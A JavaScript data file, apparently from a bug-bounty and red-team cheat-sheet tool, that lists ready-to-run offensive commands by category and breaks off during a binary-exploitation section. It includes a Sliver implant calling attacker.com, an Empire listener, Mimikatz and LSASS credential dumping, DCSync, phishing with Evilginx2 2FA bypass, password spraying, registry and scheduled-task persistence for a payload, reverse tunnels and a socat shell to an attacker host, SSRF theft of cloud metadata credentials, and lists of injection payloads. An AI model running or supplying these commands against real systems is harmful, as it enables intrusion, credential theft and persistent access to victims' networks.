// data_tools.js — BV.BBH v3 — All Tools Data

const TOOLS_DATA = {
  bugbounty:{sections:[
    {title:"Subdomain Enumeration",color:"green",tools:["subfinder","amass","assetfinder","findomain","dnsx","crt.sh","chaos"],commands:[
      {c:"# STEP 1: Passive subdomain discovery",k:"subfinder -d target.com -all -recursive -o subs_sf.txt"},
      {c:"# STEP 2: Amass (comprehensive, slower)",k:"amass enum -passive -d target.com -o subs_amass.txt"},
      {c:"# STEP 3: Assetfinder (fast)",k:"assetfinder --subs-only target.com >> subs_af.txt"},
      {c:"# STEP 4: Combine + deduplicate",k:"cat subs_sf.txt subs_amass.txt subs_af.txt | sort -u > all_subs.txt"},
      {c:"# STEP 5: DNS resolve + check live",k:"cat all_subs.txt | dnsx -resp -a -cname -o resolved.txt"},
      {c:"# STEP 6: Check HTTP/HTTPS live hosts",k:"cat resolved.txt | httpx -silent -status-code -title -tech-detect -o live_hosts.txt"},
      {c:"# STEP 7: Screenshot lo sab ka",k:"cat live_hosts.txt | aquatone -out screenshots/"},
    ]},
    {title:"URL & Content Discovery",color:"blue",tools:["katana","gospider","waybackurls","gau","paramspider","getJS","linkfinder"],commands:[
      {c:"# Katana — advanced JS-aware crawler",k:"katana -u https://target.com -d 5 -jc -kf all -o katana_urls.txt"},
      {c:"# Wayback Machine archived URLs",k:"waybackurls target.com | tee wayback_urls.txt"},
      {c:"# GAU — Get All URLs (multiple sources)",k:"gau --threads 10 target.com | tee gau_urls.txt"},
      {c:"# Combine all URLs",k:"cat katana_urls.txt wayback_urls.txt gau_urls.txt | sort -u > all_urls.txt"},
      {c:"# Parameter discovery",k:"paramspider -d target.com --level high -o params.txt"},
      {c:"# JavaScript endpoint extraction",k:"cat all_urls.txt | grep '\\.js$' | sort -u | xargs -I{} sh -c 'python3 linkfinder.py -i {} -o cli 2>/dev/null'"},
      {c:"# Secret/key hunting in JS",k:"cat all_urls.txt | grep '\\.js$' | xargs -I{} sh -c 'python3 SecretFinder.py -i {} -o cli 2>/dev/null'"},
    ]},
    {title:"Directory & File Fuzzing",color:"orange",tools:["ffuf","gobuster","dirsearch","feroxbuster"],commands:[
      {c:"# FFUF — directory fuzzing (fastest)",k:'ffuf -u https://target.com/FUZZ -w ~/SecLists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,301,302,403 -t 50 -o ffuf_dirs.txt'},
      {c:"# FFUF — file extension fuzzing",k:'ffuf -u https://target.com/FUZZ -w ~/SecLists/Discovery/Web-Content/common.txt -e .php,.html,.js,.txt,.bak,.old,.zip,.env,.sql -mc 200,301 -t 40'},
      {c:"# API endpoint fuzzing",k:'ffuf -u https://api.target.com/v1/FUZZ -w ~/SecLists/Discovery/Web-Content/api-seen-in-wild.txt -mc all -fc 404 -t 30'},
      {c:"# Gobuster vhost discovery",k:"gobuster vhost -u https://target.com -w ~/SecLists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain"},
      {c:"# Dirsearch (auto extensions)",k:"dirsearch -u https://target.com -e php,html,js,txt,bak,old,zip -t 30 -o dirsearch_out.txt"},
      {c:"# Feroxbuster (recursive)",k:"feroxbuster -u https://target.com -w wordlist.txt --extract-links -r 5 -t 40 -o ferox.txt"},
    ]},
    {title:"Automated Vuln Scanning",color:"red",tools:["nuclei","nikto","jaeles","retire.js"],commands:[
      {c:"# Nuclei — template based scanner",k:"nuclei -l live_hosts.txt -t cves/ -t exposures/ -t misconfigurations/ -severity critical,high,medium -o nuclei_results.txt"},
      {c:"# Update templates (do this regularly!)",k:"nuclei -update-templates"},
      {c:"# Nuclei specific CVE scan",k:"nuclei -u https://target.com -t cves/2021/ -t cves/2022/ -t cves/2023/ -t cves/2024/"},
      {c:"# Custom template run",k:"nuclei -u https://target.com -t /custom/templates/ -debug"},
      {c:"# Nikto web scanner",k:"nikto -h https://target.com -ssl -Tuning 1,2,3,4,5,6,8,9 -Format txt -o nikto_out.txt"},
      {c:"# Nuclei with interactsh OOB",k:"nuclei -l urls.txt -t oob/ -t vulnerabilities/ -iserver interactsh.com"},
    ]},
    {title:"XSS Hunting",color:"red",tools:["dalfox","XSStrike","kxss","DOM Invader"],commands:[
      {c:"# Dalfox — advanced XSS scanner",k:"dalfox url 'https://target.com/search?q=test' --deep-domxss --waf-evasion -o dalfox.txt"},
      {c:"# Bulk XSS from parameterized URLs",k:"cat params_urls.txt | dalfox pipe --skip-bav -o xss_results.txt"},
      {c:"# XSStrike — advanced fuzzer",k:"python3 xsstrike.py -u 'https://target.com?param=test' --fuzzer"},
      {c:"# kxss — quick reflection check",k:"cat all_urls.txt | kxss | tee xss_reflected.txt"},
      {c:"# DOM XSS hunting",k:"# Browser mein Burp DOM Invader Extension use karo\n# Ya: grep -i 'innerHTML\\|document.write\\|eval\\|location.hash' js_files/"},
    ]},
    {title:"SQLi, SSRF, IDOR Testing",color:"orange",tools:["sqlmap","SSRFmap","Autorize","corsy","jwt_tool"],commands:[
      {c:"# SQLMap from Burp request file",k:"sqlmap -r request.txt --level 5 --risk 3 --dbs --batch --random-agent"},
      {c:"# SQLMap WAF bypass",k:"sqlmap -u 'URL?id=1' --tamper=between,charencode,space2comment --dbs"},
      {c:"# SQLMap dump passwords",k:"sqlmap -r request.txt -D dbname -T users --dump"},
      {c:"# SSRF automated testing",k:"python3 ssrfmap.py -r request.txt -p url_param -m readfiles,portscan"},
      {c:"# CORS misconfiguration",k:"python3 corsy.py -u https://target.com -t 10 --headers 'Cookie: session=xxx'"},
      {c:"# JWT attacks",k:"python3 jwt_tool.py TOKEN -t https://target.com/api/user -M at -np\n# -M at = all attacks mode"},
      {c:"# IDOR testing (Burp extension Autorize)",k:"# Burp -> BApp Store -> Autorize install karo\n# Low-priv session cookie add karo, high-priv requests replay karo"},
    ]},
  ]},

  redteam:{sections:[
    {title:"C2 Frameworks",color:"red",tools:["Cobalt Strike","Sliver","Havoc","Empire","Metasploit","Brute Ratel"],commands:[
      {c:"# Sliver C2 (open source, free)",k:"sliver-server\n# Phir client:\nsliver"},
      {c:"# Sliver — MTLS listener + implant",k:"mtls\ngenerate --mtls attacker.com --os windows --arch amd64 --save /tmp/implant.exe"},
      {c:"# Havoc C2 teamserver",k:"./havoc server --profile ./profiles/havoc.yaotl -v"},
      {c:"# Metasploit HTTPS handler",k:"msfconsole -q -x 'use multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_https; set LHOST 0.0.0.0; set LPORT 443; set ExitOnSession false; run -j'"},
      {c:"# Empire PowerShell agent",k:"# Start server: ./ps-empire server\n# Start client: ./ps-empire client\nuselistener http\nset Host https://attacker.com\nexecute"},
    ]},
    {title:"Phishing & Initial Access",color:"orange",tools:["GoPhish","Evilginx2","Modlishka","SET","o365spray"],commands:[
      {c:"# GoPhish — phishing campaigns",k:"./gophish\n# Web UI: http://127.0.0.1:3333"},
      {c:"# Evilginx2 — 2FA bypass reverse proxy",k:"./evilginx2 -p ./phishlets/\n# Configure:\nphishlets hostname microsoft your-domain.com\nphishlets enable microsoft"},
      {c:"# Password spray — o365",k:"python3 o365spray.py --spray --domain target.com -u users.txt -p 'Password1' --count 1 --lockout 1"},
      {c:"# Email user enumeration",k:"python3 o365spray.py --validate --domain target.com -u users.txt"},
      {c:"# SET — social engineering",k:"sudo setoolkit"},
    ]},
    {title:"Credential Attacks",color:"red",tools:["Mimikatz","LaZagne","Responder","CrackMapExec","Hashcat","Rubeus","Kerbrute"],commands:[
      {c:"# Mimikatz credential dump",k:"privilege::debug\nsekurlsa::logonpasswords\nlsadump::sam\nlsadump::lsa /patch"},
      {c:"# LSASS dump (stealthier)",k:"# Method 1: Task Manager -> lsass.exe -> Create Dump\n# Method 2:\nprocedump.exe -accepteula -ma lsass.exe lsass.dmp\n# Then offline: mimikatz sekurlsa::minidump lsass.dmp"},
      {c:"# LaZagne — all passwords",k:"python3 laZagne.py all -oA -output /tmp/creds/"},
      {c:"# Responder — poison LLMNR/NBT-NS",k:"sudo python3 Responder.py -I eth0 -wPFv\n# NTLMv2 hashes milenge, phir hashcat se crack karo"},
      {c:"# CrackMapExec — Swiss Army Knife",k:"cme smb 192.168.1.0/24 -u user -p password --shares\ncme smb target -u Administrator -H 'NTLM_HASH' --sam"},
      {c:"# Hashcat — crack NTLMv2",k:"hashcat -m 5600 ntlmv2_hashes.txt rockyou.txt --rules-file best64.rule"},
      {c:"# Kerbrute — user enumeration",k:"./kerbrute userenum --dc 192.168.1.10 -d domain.local users.txt"},
    ]},
    {title:"Active Directory Attacks",color:"red",tools:["BloodHound","Impacket","PowerView","Certify","Rubeus","ADExplorer"],commands:[
      {c:"# BloodHound data collection",k:".\\SharpHound.exe -c All --zipfilename bh_data.zip\n# Or: python3 bloodhound.py -d domain.local -u user -p pass -c all -ns 192.168.1.10"},
      {c:"# Kerberoasting",k:"python3 GetUserSPNs.py domain.local/user:pass -dc-ip 192.168.1.10 -request -outputfile kerberoast_hashes.txt\nhashcat -m 13100 kerberoast_hashes.txt rockyou.txt"},
      {c:"# AS-REP Roasting",k:"python3 GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -dc-ip 192.168.1.10 -outputfile asrep_hashes.txt"},
      {c:"# DCSync — dump all hashes",k:"python3 secretsdump.py -just-dc domain.local/user:pass@dc.domain.local\n# Or Mimikatz:\nlsadump::dcsync /domain:domain.local /all"},
      {c:"# PowerView enumeration",k:"Import-Module PowerView.ps1\nGet-NetUser | Select samaccountname,description,pwdlastset\nGet-NetGroup -Name 'Domain Admins' | Select member\nFind-LocalAdminAccess"},
      {c:"# AD CS certificate abuse (Certify)",k:".\\Certify.exe find /vulnerable\n.\\Certify.exe request /ca:CA_NAME /template:VULN_TEMPLATE"},
    ]},
    {title:"Lateral Movement & Persistence",color:"orange",tools:["Impacket","Evil-WinRM","PSExec","chisel","SharPersist"],commands:[
      {c:"# Pass-the-Hash lateral movement",k:"python3 psexec.py -hashes :NTLM_HASH Administrator@192.168.1.10\npython3 wmiexec.py -hashes :NTLM_HASH domain/Administrator@target"},
      {c:"# Evil-WinRM",k:"evil-winrm -i 192.168.1.10 -u Administrator -p Password123\n# Or with hash:\nevil-winrm -i 192.168.1.10 -u Administrator -H NTLM_HASH"},
      {c:"# Chisel tunneling / pivoting",k:"# Attacker server:\n./chisel server -p 8080 --reverse\n# Victim:\n./chisel client attacker.com:8080 R:socks\n# Now use proxychains"},
      {c:"# Registry persistence",k:"reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /t REG_SZ /d C:\\Users\\user\\payload.exe /f"},
      {c:"# Scheduled task persistence",k:"schtasks /create /tn \"Windows Update\" /tr C:\\payload.exe /sc ONLOGON /ru SYSTEM"},
    ]},
  ]},

  pentest:{sections:[
    {title:"Network Scanning",color:"orange",tools:["nmap","masscan","rustscan","naabu","netdiscover"],commands:[
      {c:"# Step 1: Quick live host discovery",k:"nmap -sn 192.168.1.0/24 -oG live_hosts.txt"},
      {c:"# Step 2: Full port scan (fast)",k:"rustscan -a 192.168.1.10 --ulimit 5000 -- -sV -sC -oN nmap_full.txt"},
      {c:"# Step 3: Comprehensive nmap scan",k:"nmap -sV -sC -A -T4 -p- 192.168.1.10 -oN nmap_comprehensive.txt"},
      {c:"# UDP top ports",k:"nmap -sU --top-ports 200 -T4 192.168.1.10"},
      {c:"# Vulnerability scripts",k:"nmap --script vuln,safe 192.168.1.10"},
      {c:"# SMB enumeration",k:"nmap --script smb-enum-shares,smb-enum-users,smb-vuln-ms17-010 -p 445 192.168.1.10"},
      {c:"# Masscan for large ranges",k:"masscan -p 1-65535 192.168.0.0/16 --rate 10000 -oX masscan.xml"},
    ]},
    {title:"Service Enumeration",color:"blue",tools:["enum4linux","smbclient","snmpwalk","ldapsearch","smtp-user-enum"],commands:[
      {c:"# SMB full enumeration",k:"enum4linux -a 192.168.1.10 | tee enum4linux.txt"},
      {c:"# SMB shares access",k:"smbclient -L //192.168.1.10/ -N\nsmbclient //192.168.1.10/share -N"},
      {c:"# SNMP enumeration",k:"snmpwalk -c public -v1 192.168.1.10\nonesixtyone -c community.txt 192.168.1.10"},
      {c:"# LDAP enumeration",k:"ldapsearch -x -h 192.168.1.10 -b 'DC=domain,DC=local' '(objectClass=*)'\nldapdomaindump 192.168.1.10 -u 'domain\\user' -p password"},
      {c:"# FTP anonymous login",k:"ftp 192.168.1.10\n# Username: anonymous, Password: (blank)"},
      {c:"# SMTP user enumeration",k:"smtp-user-enum -M VRFY -U users.txt -t 192.168.1.10"},
    ]},
    {title:"Exploitation",color:"red",tools:["Metasploit","searchsploit","Burp Suite","sqlmap","hydra"],commands:[
      {c:"# Searchsploit — find exploits",k:"searchsploit apache 2.4.49\nsearchsploit -m 50383 # copy exploit"},
      {c:"# Metasploit EternalBlue",k:"msfconsole\nuse exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS 192.168.1.10\nset PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST YOUR_IP\nexploit"},
      {c:"# Metasploit — post exploitation",k:"# After getting meterpreter:\ngetsystem\nhashdump\nrun post/multi/recon/local_exploit_suggester"},
      {c:"# Hydra SSH brute force",k:"hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10 -t 4 -V"},
      {c:"# Hydra HTTP login",k:"hydra -L users.txt -P passwords.txt target.com http-post-form '/login:username=^USER^&password=^PASS^:Invalid credentials' -t 30"},
    ]},
    {title:"Privilege Escalation",color:"red",tools:["LinPEAS","WinPEAS","GTFOBins","PEAS","sudo_killer"],commands:[
      {c:"# Linux: LinPEAS (most comprehensive)",k:"curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh 2>/dev/null | tee linpeas_out.txt"},
      {c:"# Linux: Manual checks",k:"sudo -l\nfind / -perm -u=s -type f 2>/dev/null\ncat /etc/crontab; ls -la /etc/cron*\nuname -a; cat /etc/issue\nenv | grep -i pass"},
      {c:"# Linux: Writable files in PATH",k:"echo $PATH | tr ':' '\\n' | xargs -I{} find {} -writable 2>/dev/null"},
      {c:"# Windows: WinPEAS",k:".\\winPEASany.exe\n# Or: powershell -ep bypass -c \". .\\PowerUp.ps1; Invoke-AllChecks\""},
      {c:"# Windows: Manual checks",k:"whoami /priv\nnet localgroup administrators\nwmic service list brief | findstr /I running\nreg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated"},
      {c:"# GTFOBins — sudo binary abuse",k:"# https://gtfobins.github.io/\n# Example: sudo find . -exec /bin/sh \\;"},
    ]},
  ]},

  webapp:{sections:[
    {title:"Burp Suite Essentials",color:"blue",tools:["Burp Suite","ZAP","mitmproxy"],commands:[
      {c:"# Burp Suite setup (mandatory!)",k:"# 1. Burp Community download: portswigger.net/burp/communitydownload\n# 2. Proxy settings: 127.0.0.1:8080\n# 3. Browser mein FoxyProxy extension install karo\n# 4. CA certificate install karo: http://burpsuite/cert"},
      {c:"# Burp Repeater — manual testing",k:"# Request capture karo -> Right click -> Send to Repeater\n# Ctrl+R -> modify -> Ctrl+Enter to resend"},
      {c:"# Burp Intruder — fuzzing",k:"# Positions set karo -> Payloads tab -> Start Attack\n# Cluster bomb: multiple payloads"},
      {c:"# Burp extensions install karo",k:"# BApp Store mein dhundo:\n# - Autorize (IDOR testing)\n# - Active Scan++ (better scanning)\n# - JWT Editor (JWT attacks)\n# - Turbo Intruder (race conditions)\n# - Logger++ (request logging)"},
      {c:"# Burp Collaborator (SSRF/OAST)",k:"# Burp -> Project options -> Misc -> Collaborator\n# Or free: interactsh-client"},
    ]},
    {title:"Authentication & Session Testing",color:"purple",tools:["jwt_tool","Burp Suite","hashcat","SAML Raider"],commands:[
      {c:"# JWT — full test suite",k:"python3 jwt_tool.py TOKEN -t https://target.com/api -M at\n# Tests: none alg, key confusion, brute force, claim injection"},
      {c:"# JWT — secret brute force",k:"python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt"},
      {c:"# JWT — alg:none attack",k:"python3 jwt_tool.py TOKEN -X a"},
      {c:"# JWT — RS256 to HS256 confusion",k:"python3 jwt_tool.py TOKEN -X k -pk public.pem"},
      {c:"# OAuth — redirect_uri test",k:"# Change: ?redirect_uri=https://attacker.com\n# Test: ?redirect_uri=https://target.com.attacker.com\n# Test: ?redirect_uri=//attacker.com"},
      {c:"# Password reset token test",k:"# 1. Token predictable hai? Timestamp based?\n# 2. Token expire hota hai?\n# 3. Token reuse possible?\n# 4. Host header injection: Host: attacker.com"},
    ]},
    {title:"Injection Testing",color:"orange",tools:["sqlmap","commix","dalfox","NoSQLMap","ghauri"],commands:[
      {c:"# Command injection manual test",k:"# Test these one by one in inputs:\n; id\n| id\n` id`\n$(id)\n& id\n|| id\n%0aid"},
      {c:"# Commix automated",k:"python3 commix.py -u 'https://target.com/?ip=INJECT_HERE' --all"},
      {c:"# SSTI detection",k:"# Test in all template/input fields:\n{{7*7}} -> 49 = Jinja2/Twig\n${7*7} -> 49 = FreeMarker/Thymeleaf\n<%= 7*7 %> -> 49 = ERB\n#{7*7} -> 49 = Ruby"},
      {c:"# NoSQL injection (MongoDB)",k:"# Login bypass:\n# Username: admin, Password: {\"$gt\":\"\"}\n# JSON: {\"username\":\"admin\",\"password\":{\"$gt\":\"\"}}\npython3 nosqlmap.py --attack 1"},
      {c:"# LDAP injection",k:"# Username: *\n# Username: admin)(|(password=*\n# Username: *)(uid=*))(|(uid=*"},
    ]},
    {title:"Advanced Web Attacks",color:"teal",tools:["smuggler","Turbo Intruder","Burp","h2csmuggler"],commands:[
      {c:"# HTTP Request Smuggling",k:"python3 smuggler.py -u https://target.com -v\n# Manual: Burp HTTP Request Smuggler extension"},
      {c:"# Race conditions (Turbo Intruder)",k:"# Burp extension: Turbo Intruder\n# Template: race_single_packet_attack.py\n# Use case: coupon use, account balance, registration"},
      {c:"# CRLF injection",k:"curl -v 'https://target.com/%0d%0aSet-Cookie:injected=true'\ncurl -v 'https://target.com/page?url=https://evil.com%0d%0aContent-Length:0'"},
      {c:"# Cache poisoning",k:"# Headers to test:\nX-Forwarded-Host: evil.com\nX-Forwarded-Scheme: nothttps\nX-Original-URL: /admin\nX-Rewrite-URL: /admin"},
      {c:"# Prototype pollution",k:"# URL: ?__proto__[admin]=true\n# JSON: {\"__proto__\":{\"admin\":true}}\n# Test: ?constructor[prototype][admin]=true"},
    ]},
  ]},

  network:{sections:[
    {title:"Network Sniffing & MITM",color:"teal",tools:["Wireshark","tcpdump","bettercap","ettercap","mitmproxy"],commands:[
      {c:"# Tcpdump — CLI packet capture",k:"sudo tcpdump -i eth0 -w /tmp/capture.pcap 'not port 22'\nsudo tcpdump -i eth0 -nn port 80 or port 443"},
      {c:"# Bettercap — all-in-one MITM",k:"sudo bettercap -iface eth0\n# Phir interactive mein:\nnet.probe on\nset arp.spoof.targets 192.168.1.0/24\narp.spoof on\nnet.sniff on"},
      {c:"# SSL stripping with bettercap",k:"sudo bettercap -iface eth0\nhttp.proxy on\nset http.proxy.sslstrip true\narp.spoof on"},
      {c:"# Ettercap ARP poisoning",k:"ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//"},
      {c:"# Wireshark filters",k:"# HTTP credentials:\nhttp.request.method == POST\n# FTP/Telnet plaintext:\nftp || telnet\n# DNS queries:\ndns"},
    ]},
    {title:"Wireless Attacks",color:"orange",tools:["aircrack-ng","hashcat","Wifite","hcxdumptool","Kismet"],commands:[
      {c:"# Step 1: Monitor mode enable",k:"sudo airmon-ng check kill\nsudo airmon-ng start wlan0"},
      {c:"# Step 2: Find target network",k:"sudo airodump-ng wlan0mon"},
      {c:"# Step 3: Capture handshake",k:"sudo airodump-ng -c CHANNEL --bssid TARGET_BSSID -w /tmp/handshake wlan0mon"},
      {c:"# Step 4: Deauth to force reconnect",k:"sudo aireplay-ng --deauth 10 -a TARGET_BSSID wlan0mon"},
      {c:"# Step 5: Crack with hashcat (WPA2)",k:"hcxdumptool -o /tmp/capture.pcapng -i wlan0mon\nhcxpcapngtool -o /tmp/hash.hc22000 /tmp/capture.pcapng\nhashcat -m 22000 /tmp/hash.hc22000 rockyou.txt"},
      {c:"# Wifite — automated",k:"sudo wifite --dict /usr/share/wordlists/rockyou.txt"},
    ]},
    {title:"Pivoting & Tunneling",color:"red",tools:["chisel","ligolo-ng","proxychains","socat","sshuttle"],commands:[
      {c:"# Chisel SOCKS tunnel",k:"# Attacker:\n./chisel server -p 8080 --reverse\n# Victim:\n./chisel client ATTACKER_IP:8080 R:socks\n# Use:\nproxychains nmap -sT 10.10.10.10"},
      {c:"# Ligolo-ng (faster tunneling)",k:"# Proxy server:\n./proxy -selfcert -laddr 0.0.0.0:11601\n# Agent on victim:\n./agent -connect ATTACKER_IP:11601 -ignore-cert\n# Add route:\nip route add 10.10.10.0/24 dev ligolo"},
      {c:"# SSH dynamic tunnel",k:"ssh -D 9050 -N -f user@pivot_host\n# Then:\nexport PROXYCHAINS_CONF=/etc/proxychains.conf\nproxychains nmap internal_host"},
      {c:"# Socat port forward",k:"socat TCP-LISTEN:8080,fork TCP:internal_host:80\n# Bidirectional:\nsocat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash"},
      {c:"# Nmap firewall evasion",k:"nmap -f -D RND:10 --source-port 53 --data-length 200 target.com"},
    ]},
  ]},

  cloud:{sections:[
    {title:"AWS Hacking",color:"blue",tools:["Pacu","ScoutSuite","prowler","enumerate-iam","S3Scanner","CloudMapper"],commands:[
      {c:"# SSRF se AWS metadata nikalo",k:"curl http://169.254.169.254/latest/meta-data/\ncurl http://169.254.169.254/latest/meta-data/iam/security-credentials/\ncurl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME"},
      {c:"# Enumerate IAM permissions",k:"python3 enumerate-iam.py --access-key AKID --secret-key SECRET --region us-east-1"},
      {c:"# Pacu AWS exploitation",k:"python3 pacu.py\nimport_keys\nrun iam__enum_permissions\nrun s3__bucket_finder\nrun ec2__enum"},
      {c:"# S3 bucket enumeration",k:"# Manually:\naws s3 ls s3://bucket-name --no-sign-request\n# Automated:\npython3 s3scanner.py -b bucket_names.txt"},
      {c:"# ScoutSuite cloud audit",k:"python3 scout.py aws --access-key-id AKID --secret-access-key SECRET --report-dir ./scout_report"},
      {c:"# CloudTrail tampering check",k:"aws cloudtrail describe-trails\naws cloudtrail get-trail-status --name trail_name\naws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteTrail"},
    ]},
    {title:"GCP & Azure Hacking",color:"teal",tools:["gcloud","MicroBurst","ROADtools","AzureHound","o365spray"],commands:[
      {c:"# GCP metadata via SSRF",k:"curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/\ncurl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"},
      {c:"# Azure metadata via SSRF",k:"curl -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'\ncurl -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'"},
      {c:"# ROADtools Azure AD recon",k:"roadrecon gather -u user@tenant.com -p Password123\nroadrecon gui\nroadrecon plugin policies"},
      {c:"# MicroBurst Azure storage enum",k:"Import-Module MicroBurst.psm1\nInvoke-EnumerateAzureBlobs -Base target -GenericSearch\nInvoke-EnumerateAzureSubDomains -Base target"},
      {c:"# AzureHound for BloodHound",k:"./azurehound -u user@tenant.com -p Password list -o azurehound.json"},
    ]},
    {title:"Container & Kubernetes",color:"orange",tools:["kube-hunter","trivy","cdk","amicontained","Falco"],commands:[
      {c:"# K8s service account token abuse",k:"# Container ke andar se:\ncat /var/run/secrets/kubernetes.io/serviceaccount/token\nTOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)\ncurl -H \"Authorization: Bearer $TOKEN\" https://kubernetes.default.svc/api/v1/namespaces --insecure"},
      {c:"# kube-hunter pentest",k:"python3 kube_hunter.py --remote --host TARGET_K8S_CLUSTER\n# Or from inside:\npython3 kube_hunter.py --pod"},
      {c:"# Container escape check",k:"amicontained\ncdk evaluate --full\n# Docker socket check:\nls -la /var/run/docker.sock"},
      {c:"# Trivy container scan",k:"trivy image nginx:latest\ntrivy image --severity HIGH,CRITICAL target-image:tag"},
      {c:"# K8s RBAC enum",k:"kubectl auth can-i --list\nkubectl get clusterrolebindings -o json | python3 -c \"import json,sys; [print(b['metadata']['name'],b.get('subjects','')) for b in json.load(sys.stdin)['items']]\""},
    ]},
  ]},

  osint:{sections:[
    {title:"Domain & IP Intelligence",color:"yellow",tools:["theHarvester","Recon-ng","SpiderFoot","Shodan","Maltego"],commands:[
      {c:"# theHarvester — comprehensive OSINT",k:"theHarvester -d target.com -b google,bing,linkedin,twitter,github,hunter -l 500 -f results.html"},
      {c:"# Shodan CLI",k:"shodan search 'hostname:target.com' --fields ip_str,port,org,hostnames\nshodan host 1.2.3.4\nshodan search 'org:\"Target Company\" http.status:200'"},
      {c:"# Recon-ng full recon",k:"recon-ng\nworkspaces create target_com\nmodules load recon/domains-hosts/google_site_web\noptions set SOURCE target.com\nrun"},
      {c:"# WHOIS + reverse WHOIS",k:"whois target.com\nwhois 1.2.3.4\n# Reverse WHOIS at: viewdns.info/reversewhois/"},
      {c:"# Censys subdomain hunt",k:"# Web: search.censys.io\ncensys search 'target.com' --index-type certificates"},
    ]},
    {title:"Social Media & People OSINT",color:"orange",tools:["Sherlock","Maigret","Holehe","socialscan","Hunter.io"],commands:[
      {c:"# Sherlock — username across 300+ sites",k:"python3 sherlock.py target_username --timeout 10 --print-found"},
      {c:"# Maigret — advanced profile OSINT",k:"python3 -m maigret target_username --top-sites 1000 -HP --pdf -n 1000"},
      {c:"# Holehe — email to accounts",k:"python3 holehe.py --only-used user@target.com"},
      {c:"# Email verification",k:"# Hunter.io: https://hunter.io/email-verifier\ncurl 'https://api.hunter.io/v2/email-verifier?email=user@target.com&api_key=YOUR_KEY'"},
      {c:"# LinkedIn company employees",k:"# python3 linkedin2username.py -u YOUR_EMAIL -p YOUR_PASS -c 'Company Name'"},
    ]},
    {title:"Google Dorking & GitHub",color:"yellow",tools:["Google","Bing","GitLeaks","trufflehog","dorkSearch"],commands:[
      {c:"# Google dorks — sensitive files",k:"site:target.com ext:pdf | ext:xls | ext:docx | ext:sql | ext:env | ext:log | ext:conf"},
      {c:"# Google dorks — admin panels",k:"site:target.com inurl:admin | inurl:dashboard | inurl:panel | inurl:manager | inurl:config"},
      {c:"# Google dorks — credentials",k:'site:github.com "target.com" "api_key" OR "secret" OR "password" OR "token" OR "private_key"'},
      {c:"# GitHub secret scanning — GitLeaks",k:"gitleaks detect -s /path/to/cloned/repo -v --report-format json -r gitleaks.json"},
      {c:"# TruffleHog — deep git history",k:"trufflehog github --repo https://github.com/target/repo --only-verified"},
      {c:"# Shodan dorking",k:"# Exposed admin panels:\nhttp.title:\"admin\" org:target\n# Default creds:\nhttp.title:\"router\" country:IN\n# Exposed cameras:\nscreenshot.label:webcam"},
    ]},
  ]},

  mobile:{sections:[
    {title:"Android Testing",color:"purple",tools:["Frida","Objection","APKTool","jadx","MobSF","adb"],commands:[
      {c:"# APK decompile with jadx (best for reading code)",k:"jadx -d output_dir/ target.apk\n# GUI version:\njadx-gui target.apk"},
      {c:"# APKTool — decompile + rebuild",k:"apktool d target.apk -o decompiled/\n# Modify + rebuild:\napktool b decompiled/ -o modified.apk"},
      {c:"# MobSF static + dynamic analysis",k:"docker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf\n# Upload APK at http://localhost:8000"},
      {c:"# Frida dynamic instrumentation",k:"# Start frida-server on device (rooted):\nadb push frida-server /data/local/tmp/\nadb shell 'chmod 755 /data/local/tmp/frida-server && /data/local/tmp/frida-server &'\n# Run script:\nfrida -U -f com.target.app -l bypass.js --no-pause"},
      {c:"# Objection — SSL pinning bypass",k:"objection -g com.target.app explore\n# Inside objection:\nandroid sslpinning disable\nandroid root disable\nandroid intent launch_activity com.target.app.LoginActivity"},
      {c:"# ADB useful commands",k:"adb devices\nadb logcat | grep -i 'password\\|token\\|secret\\|key\\|auth'\nadb shell pm list packages | grep target\nadb backup -apk -noshared com.target.app -f backup.ab"},
    ]},
    {title:"iOS Testing",color:"blue",tools:["Frida","Objection","class-dump","iProxy","SSL Kill Switch","Clutch"],commands:[
      {c:"# iOS app binary analysis",k:"class-dump -H TargetApp -o Headers/\nstrings TargetApp | grep -iE 'password|token|key|secret|api|url|endpoint'"},
      {c:"# Frida on iOS",k:"# Install Frida via Cydia on jailbroken device\nfrida-ps -Ua  # list running apps\nfrida -U -f com.target.app -l ios_bypass.js --no-pause"},
      {c:"# Objection iOS",k:"objection -g com.target.app explore\n# Inside:\nios sslpinning disable\nios jailbreak disable\nios keychain dump\nios nsuserdefaults get"},
      {c:"# Network traffic capture",k:"# Method 1: Charles Proxy (paid)\n# Method 2: mitmproxy\nmitmproxy --mode transparent\n# Device mein HTTP proxy set karo: YOUR_IP:8080"},
    ]},
  ]},

  exploit:{sections:[
    {title:"Binary Exploitation Basics",color:"red",tools:["pwntools","GDB-peda","pwndbg","ROPgadget","checksec"],commands:[
      {c:"# checksec — binary protections check karo",k:"checksec --file=./binary\n# RELRO, Stack canary, NX, PIE, ASLR sab check hoga"},
      {c:"# GDB with PEDA setup",k:"echo 'source ~/peda/peda.py' >> ~/.gdbinit\ngdb ./binary\n# PEDA commands:\npeda> pattern create 200\npeda> run < input\npeda> pattern offset ADDR"},
      {c:"# ROPgadget — find ROP gadgets",k:"ROPgadget --binary ./binary --rop --depth 5\nROPgadget --binary libc.so --string '/bin/sh'\nROPgadget --binary ./binary --ret"},
